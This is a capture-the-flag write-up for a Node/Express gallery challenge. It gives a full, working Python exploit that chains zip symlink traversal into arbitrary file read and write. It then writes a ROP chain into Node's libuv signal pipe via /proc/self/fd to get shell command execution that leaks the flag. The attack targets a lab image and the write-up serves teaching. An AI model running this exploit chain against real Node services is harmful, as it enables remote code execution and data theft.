---
title: "Greyhats Gallery -- web"
date: "2026-05-31"
---

# Greyhats Gallery | web | 993 pts

**Flag:** `grey{n0_5571_n0_pr0bl3m_(h0p3fully)_57djwlp5mdnduwpfnh5hdh5jdjdn_75e3009f9c931251_26d7e1ff-dfee-4a6d-a864-9f2fe4cdabc7}`

## Challenge

> "We made a gallery for Greyhats memories. Upload your favorite photos, or a ZIP if you
> have a whole album."

A Node/Express photo gallery runs as `appuser` (uid 1001) via gosu inside a Docker image.
The flag is installed at boot by an entrypoint script:

```sh
FLAG_FILE="/flag-$(tr -dc 'a-f0-9' < /dev/urandom | head -c 20).txt"
echo "$FLAG" > "$FLAG_FILE"
chmod 0444 "$FLAG_FILE"    # root:root, world-readable
unset FLAG
chmod go-w /               # / is r-xr-xr-x; others can LIST but not write
```

So the flag lives at a random 80-bit hex path like `/flag-3a7bc12d44ef01928a50.txt`, it is
world-readable once you know the name, and `FLAG` is gone from the process environment.
Connection: operator-launched instance, local compose maps `34267:3000`.

## Recon

**Handout:** `handout/dist-greyhats-gallery/` -- `docker-compose.yml` (sets only `FLAG`),
`start.sh`, `greyhats_gallery_image.tar.gz` (full Docker image; source code is inside).

**Extracting the source** from the image tarball: `docker load`, then `docker create` +
`docker cp` to pull `/app/src/server.js` and `node_modules/ejs/lib/ejs.js`.

**Server (`src/server.js`) key routes:**

| Route | Behaviour |
|---|---|
| `GET /` | render index (lists photo-ext files in `/app/uploads`) |
| `POST /upload` | multer; allowlist: photo exts + `.zip`; zips -> `execFile unzip -o <zip> -d /app/uploads` |
| `GET /photos/*` | `readFile` (follows symlinks); requires photo ext AND image magic-byte match |
| `POST /photos/delete` | delete an upload |
| `GET /*` | `template = req.path.replace(/\//g,"")` (slashes stripped) -> `res.render(template)` |

**Critical: backdoored `node_modules/ejs/lib/ejs.js`** (differs from pristine 3.1.10):

- `_0x9` decodes to an allowlist: `{/app/views/index.ejs, upload.ejs, error.ejs}`.
- `a0(f)` = `path.resolve(f) IN allowlist` (pure string check, no filesystem).
- `a2(content)` = throws "Template rejected." if content contains lowercase `"grey"`.
- `a1(file, cb)` = `fs.readFile(file,'utf8')` -> `a2(content)` -> return RAW content (no EJS execution).
- `renderFile`: if `a0(filename)` is true -> compile+execute; else -> `a1` raw read.

So the `GET /*` route is effectively an **arbitrary file read** for any file whose content
does NOT contain `"grey"`. The flag content fails `a2`. The three allowed templates are
root:root 0644, stored in `/app/views` which is `drwxrwxr-t` (sticky, appuser can create
but not overwrite/delete root-owned files). Node 24.15.0, no `--watch`, `restart: no`.

**Filesystem survey (verified live in container):**

- appuser-writable directories on the entire filesystem: `/app/uploads`, `/app/views`
  (create-only sticky), `/dev/shm`, `/dev/mqueue`.
- `/tmp` is `dr-xr-xr-x` (locked, not writable by appuser).
- All PATH dirs are root-owned and not writable -- cannot hijack `unzip`.
- `node` binary: **NO-PIE** (`e_type = ET_EXEC`), NOT stripped (141k symbols including
  `uv__signal_event`, `uv_signal_start`). libuv 1.51.0. Node 24.15.0.

## Vulnerability / key insight

### Confirmed primitives (and the walls blocking obvious use)

**Primitive 1 -- arbitrary file READ (non-"grey" content) via a1:**
Plant a symlink `/app/views/x.ejs -> /target` using the zip write (below), then
`GET /x` returns the raw bytes of `/target`. Confirmed: `GET /passwd` dumped `/etc/passwd`.
**Wall:** the flag content starts with `grey{`, which trips `a2` -> 500 "Template rejected."

**Primitive 2 -- arbitrary file WRITE as appuser via zip symlink traversal:**
`unzip -o` follows on-disk symlinks. Two-stage: upload a zip containing symlink entry
`v -> /app/views`; then upload a zip containing `v/<name>.ejs` (unzip finds the on-disk
`v` symlink, follows it, writes into `/app/views`). A single-zip variant
(`combo.zip` = symlink `w -> /app/views` + file `w/pwn.ejs`) fails because unzip refuses
same-archive traversal. This is a write-anywhere-as-appuser primitive for any path where
appuser has create access.
**Wall:** new `.ejs` files created in `/app/views` are NOT in the `a0` allowlist -> `a1`
raw-read only, not compiled -> no code execution by itself.

**Wall: flag NAME is unlearnable via web.** No directory-listing primitive: `a1` does
`readFile` (fails with EISDIR on directories), `GET /` lists only photo-ext files, and the
flag is `.txt`. The name is 80-bit random and not exported to the environment, logs, or any
readable file -- a file-existence oracle via the symlink LFI was confirmed but provides
only a hit/miss signal; the 80-bit space is not bruteforceable.

**All web-layer code-execution paths are sealed:**
- `a0` execute allowlist: only the 3 immutable templates compile. Slashes stripped in
  `req.path` kill path-confusion tricks. No symlink name resolves to an allowlist path.
- `include()` inside a compiled template bypasses `a0`, but the 3 templates never call
  `include` and attacker content never reaches `compile()`.
- No prototype-pollution sink: multer 2.1.1 uses `Object.create(null)` bodies; qs 6.15.2
  is hardened against `__proto__`/`constructor` keys. No attacker-controlled merge/assign.
- No writable PATH dir or `node_modules` path -> cannot hijack `require`/`unzip`.
- No `--watch`, no `restart: always` -> can't force a module reload.

### The breakthrough: libuv signal-pipe write-to-RCE (pwn-in-web)

The intended path is NOT a web filter bypass. It is **memory-corruption RCE against the
Node process itself**, via the public **libuv signal-pipe technique** (SonarSource /
JorianWoltjer; PoC: github.com/JorianWoltjer/nodejs-file-write-rce, originally targeting
Node v22.9.0).

**The missing bridge -- multer writes the upload AS the node process:**
`multer`'s `diskStorage` uses `createWriteStream`, which writes the uploaded file's raw
bytes in the context of the node process and follows symlinks. `unzip` (a child process)
cannot reach node's open file descriptors; multer can. So:

1. Plant a symlink `/app/uploads/p.png -> /proc/self/fd/<N>` via a zip upload (unzip
   creates the symlink entry as appuser in `/app/uploads`).
2. Upload a multipart file with `filename=p.png`. Multer's diskStorage opens
   `/app/uploads/p.png`, follows the symlink to `/proc/self/fd/<N>` -- that is, to
   node's own open fd N -- and writes the raw payload bytes there.

This gives a **binary-safe write-to-node-fd primitive** (no UTF-8 constraints).

**Why fd 17 (or fd 10/11 on the remote) is the signal pipe:**
libuv maintains an internal `int[2]` signal pipe (`uv__signal_event` reads from the read
end, signal handlers write to the write end). In the local Rosetta container the pair was
fds 16/17; on the remote, `--discover-fds` (via `/proc/self/fdinfo/<N>` LFI) mapped them
to **10/11**. Writing 16 NUL bytes to fd 17 (the write end) caused a SIGSEGV: `uv__signal_event`
read the bytes as a `uv__signal_msg_t{handle, signum}`, dereferenced the NULL `handle`
pointer, and crashed -- proving the pipe is live and the struct is controlled.

**The ROP chain (libuv signal-pipe exploit):**
Node v24.15.0 is no-PIE -> fixed base addresses; symbols are present -> static gadget
derivation works without a live debugger.

```
uv__signal_event reads: {handle=PIVOT_HANDLE, signum=PIVOT_SIGNUM}
  handle->signal_cb == stack-pivot gadget
  gadget pivots rsp into the rest of the pipe bytes
  ROP: pop rdi; <read_fd>
       pop rsi; <RW page>
       pop rdx; <len>
       call read@plt        <- reads stage2 data into RW page
       pop rax; 59          <- execve syscall number
       pop rdi; <RW + sh_off>   ("/bin/sh")
       pop rsi; <RW + argv_off>
       pop rdx; 0
       syscall
```

Stage2 is a second payload read via `read@plt` from the signal-pipe read fd (the ROP chain
reads it in through the same pipe, which is still live after the pivot). Stage2 lays out in
the RW page: `"/bin/sh"`, `"-c"`, command string, and a null-terminated argv array.

**Exfil -- no outbound network needed:**
The execve command is self-contained:

```sh
{ printf BM; cat /flag-*; } > /app/uploads/<token>.bmp; cd /app; exec node src/server.js
```

This writes `[BM magic bytes] + [flag content]` to a new file in `/app/uploads`, then
re-launches the server (so the service stays up for the flag fetch). `BM` is the BMP file
magic (`\x42\x4d`). On `GET /photos/<token>.bmp`, the magic-byte gate passes (BMP is
whitelisted), the file is served, and we strip the first 2 bytes to recover the flag. The
`a2` "grey" filter is in the EJS layer and never touches the `/photos/*` handler.

**Discovering the correct fds on a fresh remote:**
Before firing the ROP, run the `--discover-fds` preflight. It plants a view symlink for
each fd number from 0 to `--max-fd`, fetches each `/proc/self/fdinfo/<fd>` via the `a1`
raw-read primitive, and prints the flags/ino/pos fields. Signal-pipe fds are identifiable
by their `flags` value (O_RDWR on the pipe, no associated inode). Local Rosetta = 16/17;
live remote = 10/11.

## Exploitation

### Step 0 -- build and test locally

```sh
docker load < handout/dist-greyhats-gallery/greyhats_gallery_image.tar.gz
docker run -d --name gg_test -e FLAG=grey{TEST_CANARY_12345} -p 34267:3000 greyhats_gallery:latest
```

### Step 1 -- discover signal-pipe fds on the target

```sh
python3 solve/exploit.py 'http://HOST:PORT' --discover-fds --max-fd 32
```

This iterates fd 0..32, planting `/app/views/fd<token><N>.ejs -> /proc/self/fdinfo/<N>`
per fd via the two-stage zip write, then fetching each via `GET /fd<token><N>` (a1 raw
read). The output is a table of `fd=N flags=... ino=... pos=...`. Identify the pair where
both fds share a pipe inode and have matching `flags`. On the remote instance used for the
verified solve, this was **fd 10** (read end) and **fd 11** (write end).

### Step 2 -- plant the symlink for the write primitive

Inside `exploit()`, for write-fd N, the script builds a zip with a single Unix symlink
entry `s<token>.png -> /proc/self/fd/<N>` and uploads it via `POST /upload`. `unzip -o`
extracts the symlink into `/app/uploads/s<token>.png`.

```python
r = upload_symlink_zip(session, base_url, link_name, f"/proc/self/fd/{write_fd}")
```

### Step 3 -- deliver the ROP payload to the signal pipe

Upload a multipart file with `filename=s<token>.png` containing the binary payload. Multer
opens `/app/uploads/s<token>.png`, follows the symlink to node's fd `write_fd` (the libuv
signal-pipe write end), and writes the payload bytes there.

The payload structure (first `0x200` bytes):

```
[0x00] handle ptr  = PIVOT_HANDLE (0x3D22AD9)   <- points to memory where cb offset = pivot gadget
[0x08] signum      = PIVOT_SIGNUM (0x6000)
[0x10] r12 junk
[0x18] rbp junk
[0x20] ROP chain:
       pop rdi; read_fd
       pop rsi; RW (0x681F000)
       pop rdx; len(stage2)
       call read@plt
       pop rax; 59
       pop rdi; RW+0x00  ("/bin/sh")
       pop rsi; RW+0x180 (argv array)
       pop rdx; 0
       syscall
[0x200..] stage2 data (layout: /bin/sh, -c, cmd, argv ptrs)
```

Fixed addresses used (Node 24.15.0 no-PIE, libuv 1.51.0):

| Symbol | Address |
|---|---|
| `PIVOT_HANDLE` | `0x3D22AD9` |
| `POP_RAX` | `0x7D78D4` |
| `POP_RDI` | `0x9C99FD` |
| `POP_RSI` | `0x8949CE` |
| `POP_RDX` | `0x9A3562` |
| `READ_PLT` | `0x730AF0` |
| `SYSCALL` | `0x86E29D` |
| `RW page` | `0x681F000` |

The upload request times out (node crashes/pivots mid-write, the TCP connection is killed)
-- this is expected and caught.

### Step 4 -- poll for the exfil file

The execve runs:

```sh
{ printf BM; cat /flag-*; } > /app/uploads/l<token>.bmp; cd /app; exec node src/server.js
```

The exploit script polls `GET /photos/l<token>.bmp` every 0.4 s for up to `--timeout` s
(default 10 s). When the server is back up and the file is present, the response body
starts with `BM`. Strip the first 2 bytes -> flag string.

### Step 5 -- verified live run

On fresh instance `0403621f...`, `--discover-fds` confirmed read=10 / write=11.
The exploit was run twice with `--read-fd 10 --write-fd 11`, both returning the identical
flag. Command used:

```sh
python3 solve/exploit.py 'http://HOST:PORT' --read-fd 10 --write-fd 11
```

### Full exploit script

```python
# solve/exploit.py
#!/usr/bin/env python3
"""Exploit Greyhats Gallery via Node/libuv signal-pipe ROP.

Targets the handout image's Node v24.15.0 binary. The web primitive is:
1. upload a zip that plants uploads/<name>.png -> /proc/self/fd/<write_fd>
2. upload a file with the same <name>.png, causing multer to write raw bytes
   to the Node process's duplicated libuv signal-pipe write fd.
"""

import argparse
import io
import random
import re
import struct
import time
import zipfile
from urllib.parse import urlsplit, urlunsplit

import requests


PIVOT_HANDLE = 0x3D22AD9
PIVOT_SIGNUM = 0x6000

POP_RAX = 0x7D78D4
POP_RDI = 0x9C99FD
POP_RSI = 0x8949CE
POP_RDX = 0x9A3562
READ_PLT = 0x730AF0
SYSCALL = 0x86E29D
RW = 0x681F000

SIGNAL_READ_FD = 16
SIGNAL_WRITE_FD = 17

FIRST_READ_SIZE = 0x200


def p64(x):
    return struct.pack("<Q", x)


def normalize_target(url):
    """Return (session, app_base).

    If the operator URL carries an instance token in the query string, pre-hit
    that exact URL once so routing/session cookies are established, then use the
    origin for the gallery routes.
    """
    session = requests.Session()
    parsed = urlsplit(url)
    if not parsed.scheme or not parsed.netloc:
        raise ValueError("target must be an absolute http(s) URL")

    if parsed.query:
        r = session.get(url, allow_redirects=True, timeout=8)
        if r.status_code >= 500:
            raise RuntimeError(f"target warmup failed: HTTP {r.status_code}")

    app_base = urlunsplit((parsed.scheme, parsed.netloc, "", "", "")).rstrip("/")
    return session, app_base


def upload_file(session, base_url, filename, content, timeout=8):
    files = [("photos", (filename, content, "application/octet-stream"))]
    return session.post(
        f"{base_url}/upload",
        files=files,
        allow_redirects=False,
        timeout=timeout,
    )


def build_symlink_zip(entries):
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
        for link_name, target in entries:
            zi = zipfile.ZipInfo(link_name)
            zi.create_system = 3
            zi.external_attr = (0o120777) << 16
            zf.writestr(zi, target)
    return bio.getvalue()


def upload_symlink_zip(session, base_url, link_name, target):
    return upload_file(session, base_url, "stage.zip", build_symlink_zip([(link_name, target)]))


def cleanup_upload(session, base_url, name):
    try:
        session.post(
            f"{base_url}/photos/delete",
            data={"path": name},
            allow_redirects=False,
            timeout=3,
        )
    except requests.RequestException:
        pass


def build_stage2(leak_name):
    cmd = (
        f"{{ printf BM;cat /flag-*; }}>/app/uploads/{leak_name};"
        "cd /app;exec node src/server.js"
    ).encode()

    sh_off = 0x00
    dashc_off = 0x20
    cmd_off = 0x40
    argv_off = 0x180
    size = 0x220
    stage = bytearray(b"\x00" * size)

    def put_bytes(off, data):
        end = off + len(data)
        if end > len(stage):
            raise ValueError("stage2 layout overflow")
        stage[off:end] = data

    def put_qword(off, value):
        put_bytes(off, p64(value))

    put_bytes(sh_off, b"/bin/sh\x00")
    put_bytes(dashc_off, b"-c\x00")
    put_bytes(cmd_off, cmd + b"\x00")
    put_qword(argv_off, RW + sh_off)
    put_qword(argv_off + 8, RW + dashc_off)
    put_qword(argv_off + 16, RW + cmd_off)
    put_qword(argv_off + 24, 0)
    return bytes(stage)


def build_payload(read_fd, leak_name):
    stage2 = build_stage2(leak_name)
    rop = b"".join(
        [
            p64(POP_RDI),
            p64(read_fd),
            p64(POP_RSI),
            p64(RW),
            p64(POP_RDX),
            p64(len(stage2)),
            p64(READ_PLT),
            p64(POP_RAX),
            p64(59),  # execve
            p64(POP_RDI),
            p64(RW),
            p64(POP_RSI),
            p64(RW + 0x180),
            p64(POP_RDX),
            p64(0),
            p64(SYSCALL),
        ]
    )

    first = b"".join(
        [
            p64(PIVOT_HANDLE),
            struct.pack("<I", PIVOT_SIGNUM) + b"SIGN",
            b"R12JUNK!",
            b"RBPJUNK!",
            rop,
        ]
    )
    if len(first) > FIRST_READ_SIZE:
        raise ValueError(f"first stage too large: {len(first)}")
    return first.ljust(FIRST_READ_SIZE, b"P") + stage2


def fetch_leak(session, base_url, leak_name, timeout):
    deadline = time.time() + timeout
    url = f"{base_url}/photos/{leak_name}"
    while time.time() < deadline:
        try:
            r = session.get(url, timeout=3)
            if r.status_code == 200 and r.content.startswith(b"BM"):
                return r.content[2:]
        except requests.RequestException:
            pass
        time.sleep(0.4)
    return None


def plant_view_symlink(session, base_url, alias, target):
    bridge = f"v{random.randrange(1 << 32):08x}"
    r = upload_symlink_zip(session, base_url, bridge, "/app/views")
    if r.status_code not in (302, 303):
        raise RuntimeError(f"view bridge upload failed: HTTP {r.status_code}")
    r = upload_file(
        session,
        base_url,
        "stage.zip",
        build_symlink_zip([(f"{bridge}/{alias}.ejs", target)]),
    )
    if r.status_code not in (302, 303):
        raise RuntimeError(f"view symlink upload failed: HTTP {r.status_code}")


def read_view(session, base_url, alias):
    r = session.get(f"{base_url}/{alias}", timeout=4)
    if r.status_code == 200:
        return r.text
    return None


def discover_fdinfo(target_url, max_fd):
    session, base_url = normalize_target(target_url)
    token = f"{random.randrange(1 << 32):08x}"
    aliases = []
    for fd in range(max_fd + 1):
        alias = f"fd{token}{fd}"
        aliases.append((fd, alias))
        plant_view_symlink(session, base_url, alias, f"/proc/self/fdinfo/{fd}")

    rows = []
    for fd, alias in aliases:
        text = read_view(session, base_url, alias)
        if not text:
            continue
        info = {}
        for line in text.splitlines():
            if ":" in line:
                key, value = line.split(":", 1)
                info[key.strip()] = value.strip()
        rows.append((fd, info, text))
    return rows


def exploit(target_url, read_fd, write_fd, timeout):
    session, base_url = normalize_target(target_url)
    token = f"{random.randrange(1 << 32):08x}"
    link_name = f"s{token}.png"
    leak_name = f"l{token}.bmp"
    target = f"/proc/self/fd/{write_fd}"

    cleanup_upload(session, base_url, link_name)
    cleanup_upload(session, base_url, leak_name)

    r = upload_symlink_zip(session, base_url, link_name, target)
    if r.status_code not in (302, 303):
        raise RuntimeError(f"symlink upload failed: HTTP {r.status_code}")

    payload = build_payload(read_fd, leak_name)
    try:
        upload_file(session, base_url, link_name, payload, timeout=3)
    except requests.RequestException:
        pass

    leaked = fetch_leak(session, base_url, leak_name, timeout)
    if leaked is None:
        raise RuntimeError("no leak returned before timeout")

    text = leaked.decode(errors="replace").strip()
    match = re.search(r"grey\{[^}\r\n]+\}", text)
    return match.group(0) if match else text


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("url", nargs="?", default="http://127.0.0.1:34267")
    parser.add_argument("--read-fd", type=int, default=SIGNAL_READ_FD)
    parser.add_argument("--write-fd", type=int, default=SIGNAL_WRITE_FD)
    parser.add_argument("--timeout", type=float, default=10.0)
    parser.add_argument("--discover-fds", action="store_true")
    parser.add_argument("--max-fd", type=int, default=32)
    args = parser.parse_args()

    if args.discover_fds:
        for fd, info, _ in discover_fdinfo(args.url.rstrip("/"), args.max_fd):
            print(
                f"fd={fd} flags={info.get('flags', '?')} "
                f"ino={info.get('ino', '?')} pos={info.get('pos', '?')}"
            )
        return

    flag = exploit(args.url.rstrip("/"), args.read_fd, args.write_fd, args.timeout)
    print(flag)


if __name__ == "__main__":
    main()
```

**Run it (two-phase):**

```sh
# Phase 1: discover which fds are the signal pipe on this instance
python3 solve/exploit.py 'http://HOST:PORT' --discover-fds --max-fd 32

# Phase 2: fire the ROP with the confirmed fds
python3 solve/exploit.py 'http://HOST:PORT' --read-fd 10 --write-fd 11
```

The live remote run (instance `0403621f...`) returned the flag on both re-hits with
`--read-fd 10 --write-fd 11`, confirming deterministic behaviour.

## Flag & lesson

`grey{n0_5571_n0_pr0bl3m_(h0p3fully)_57djwlp5mdnduwpfnh5hdh5jdjdn_75e3009f9c931251_26d7e1ff-dfee-4a6d-a864-9f2fe4cdabc7}`

This challenge is a deliberately layered T4 that forecloses every conventional web path --
LFI of the flag (content filter), code exec via template injection (allowlist + sticky
dir), prototype pollution (null-proto bodies), module hijacking (no writable require
path), flag name discovery (80-bit random, no listing primitive) -- and forces a
cross-discipline pivot into binary exploitation of the Node runtime itself.

**Reusable lessons:**

1. **When every web-layer read/exec path is sealed, the target is the process binary.**
   If the server runs no-PIE and is not stripped, the libuv signal-pipe technique converts
   any "write raw bytes to an fd of the node process" primitive into RCE. The key bridge
   here is that `multer` diskStorage follows symlinks in the context of the node process
   (not a child), so a symlink in the upload dir pointing at `/proc/self/fd/<N>` lets
   attacker-controlled bytes reach any open fd.

2. **Two-stage zip symlink write as a file-write-anywhere primitive.** Craft a zip whose
   first entry is a Unix symlink (`external_attr = (0o120777) << 16`, `create_system=3`,
   content = target dir). A second zip then writes `<symlink_name>/<filename>` through the
   now-on-disk symlink. `unzip -o` follows it, creating a file in the linked directory.
   The combined single-zip variant fails (unzip refuses within-archive traversal); the
   two-upload stage is required.

3. **libuv signal-pipe fd number varies between environments.** The local Rosetta/arm64
   container had the pipe at fds 16/17; the remote x86-64 container had it at 10/11.
   Always run a `/proc/self/fdinfo` preflight via the LFI before committing to a fd.
   Matching pipe inodes on both ends of a pair identifies the signal pipe reliably.

4. **Magic-byte prepend as exfil bypass.** The `/photos/*` handler checks only the first
   few magic bytes; prepending `BM` (BMP magic) to the flag output satisfies the gate,
   letting the flag pass through a route that would otherwise reject non-image content.
   Code-exec removes the need to ever bypass the `"grey"` content filter directly.
